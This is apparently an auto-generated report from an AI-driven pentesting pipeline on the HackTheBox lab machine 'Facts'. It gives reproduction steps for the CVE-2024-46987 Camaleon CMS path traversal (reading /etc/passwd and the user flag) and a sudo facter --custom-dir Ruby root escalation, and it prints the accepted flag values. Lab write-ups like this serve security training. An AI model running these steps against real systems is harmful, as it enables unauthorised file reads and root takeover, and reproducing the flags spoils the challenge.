# Facts (HTB machine 829)

- **Difficulty** 33 (Easy), Linux
- **Started** 2026-11-26T12:04:39Z, IP `10.129.244.96`
- **ArTeX task** 33
- **User flag** `58d1a1e0c987d8724c194229c43462c4` — accepted
- **Root flag** `08610a98584997861723ae044b9599b0` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 199 blobs referencing `10.129.244.96`.
- ArTeX task `33`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — CVE-2024-46987: authenticated path traversal in Camaleon CMS /admin/media/download_private_file?file= allows arbitrary file read; with a self-registered … (finding #63, `path_traversal`)
  - **high** — trivia may run "(ALL) NOPASSWD: <redacted>"; a custom fact loaded via --custom-dir executes Ruby, giving root and the root flag. (finding #64, `sudo_privesc`)

## Evidence-backed expansion

### Enumeration

- Host/service: facts.htb → 10.129.244.96:80, nginx/1.26.3 fronting a Rails Camaleon CMS instance (camaleon_cms/admin/* assets; theme asset query ver=4.2.2, exact CMS version not independently fingerprinted in this run). (finding #63)
- Endpoint: GET /admin/media/download_private_file, parameter file. (finding #63)
- Precondition: any authenticated account; self-registration at POST /admin/register is enabled (CAPTCHA-protected). (finding #63)
- Same root cause reachable for any path the web user can read; only the paths listed above were verified. (finding #63)
- Asset: HackTheBox host facts (10.129.244.96), Linux, SSH:22. (finding #64)
- Account: trivia (uid 1000) and its sudoers policy. (finding #64)
- Interface: /usr/bin/facter (any installed version supporting --custom-dir, i.e. Facter ≥ 3.x), invoked through sudo without a password. (finding #64)
- Related weakness: #63 path traversal (supplies the SSH key + passphrase) — not merged here. (finding #64)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #63 (high, `path_traversal`) — CVE-2024-46987: authenticated path traversal in Camaleon CMS /admin/media/download_private_file?file= allows arbitrary file read; with a self-registered role=client account I read …**
- **Attack path:** Camaleon CMS on facts.htb (http://10.129.244.96) exposes an authenticated media-download action, GET /admin/media/download_private_file?file=<path>, that passes the user-supplied file value to a file read without canonicalisation or confinement to the private-media directory. Any logged-in account — including a self-registered role=client account — can therefore traverse out of the intended directory with ../ sequences and read arbitrary files readable by the web application user (reported as CVE-2024-46987).
- **Reproduction / commands:** (1) Obtain a session. Either register (GET /admin/register → extract authenticity_token; GET /captcha?len=5; POST /admin/register with authenticity_token, user[first_name], user[last_name], user[email], user[username], user[password], user[password_confirmation], captcha … (2) Confirm the session: GET /admin/dashboard → 200 (9252 bytes). (3) Traverse: GET /admin/media/download_private_file?file=../../../../etc/passwd → 200, body starts root:x:0:0:root:/root:/bin/bash. (4) Read the user flag: GET /admin/media/download_private_file?file=../../../../home/william/user.txt → 200, 33 bytes: <hex omitted>.

**Finding #64 (high, `sudo_privesc`) — trivia may run "(ALL) NOPASSWD: <redacted>"; a custom fact loaded via --custom-dir executes Ruby, giving root and the root flag.**
- **Attack path:** The local user trivia on the HackTheBox host facts (10.129.244.96) has a sudoers rule (ALL) NOPASSWD: <redacted> facter supports --custom-dir <dir>, which loads and evaluates arbitrary Ruby fact files. Running it under sudo therefore executes attacker-controlled Ruby as root; a one-line custom fact ran cat /root/root.txt and returned the root flag.
- **Reproduction / commands:** (1) SSH in as trivia and confirm the sudo policy: sudo -n -l → User trivia may run the following commands on facts: / (ALL) NOPASSWD: <redacted> (2) Confirm the boundary (optional control): sudo -n /bin/cat /root/root.txt → sudo: a password is required. (3) Drop a custom fact that runs a command as the (root) facter process: cat > /tmp/pwn/x.rb <<'EOF' Facter.add(:x) do system("cat /root/root.txt") (4) Execute facter under sudo with that directory: sudo -n /usr/bin/facter --custom-dir=/tmp/pwn x → stdout: <hex omitted> then true (the fact's setcode returns nil/true after system prints the file).

### Privilege escalation

- **Finding #63 (high) — CVE-2024-46987: authenticated path traversal in Camaleon CMS /admin/media/download_private_file?file= allows arbitrary file read; with a …:** Camaleon CMS on facts.htb (http://10.129.244.96) exposes an authenticated media-download action, GET /admin/media/download_private_file?file=<path>, that passes the user-supplied file value to a file read without canonicalisation or confinement to the private-media directory. Any logged-in account — including a self-registered role=client account — can therefore traverse out of the intended directory with ../ sequences and read arbitrary files readable by the web application …
- **Finding #64 (high) — trivia may run "(ALL) NOPASSWD: <redacted>"; a custom fact loaded via --custom-dir executes Ruby, giving root and the root flag.:** The local user trivia on the HackTheBox host facts (10.129.244.96) has a sudoers rule (ALL) NOPASSWD: <redacted> facter supports --custom-dir <dir>, which loads and evaluates arbitrary Ruby fact files. Running it under sudo therefore executes attacker-controlled Ruby as root; a one-line custom fact ran cat /root/root.txt and returned the root flag.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 829).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=33` has status `done`, completed `2026-11-26T12:21:10.514633+00:00`.
- Findings recorded for this task: 2 (finding IDs #63, #64).
- Measured impact recorded in finding reports: #63: Executed live against 10.129.244.96, with the low-privilege self-registered account hax1 (user id 5, role client): 3 of 4 attempted traversal targets returned real file content: /etc/passwd → HTTP 200, application/octet-stream, 1809 bytes, body begins … | #64: 1 of 1 delivered custom-fact payloads executed as root and returned the flag (sudo -n /usr/bin/facter --custom-dir=/tmp/pwn x → <hex omitted>). The defense boundary is exactly the sudoers entry: as a control, the same sudo session was denied a plain root file read — sudo -n …

### Source references

- Queue entry: `notes/queue.json` (id 829, slug `facts-829`, state `solved`, retired `true`).
- Task record: `data/tasks/33/` (86 files; task name `HTB Facts (10.129.244.96)`).
- Local ARTEX task DB findings: #63, #64.
- Captured transcripts: `data/transcripts/conv-64.jsonl`, `data/transcripts/conv-65.jsonl`, `data/transcripts/exp33-planner.jsonl`, `data/transcripts/exp33-worker-i449.jsonl`, `data/transcripts/exp33-worker-i455.jsonl`, `data/transcripts/exp33-worker-i459.jsonl`, `data/transcripts/exp33-worker-i462.jsonl`, `data/transcripts/exp33-worker-i464.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 199 blobs referencing `10.129.244.96`.
- Historical ARTEX run log: `.work/logs/box-829.log` (main checkout).
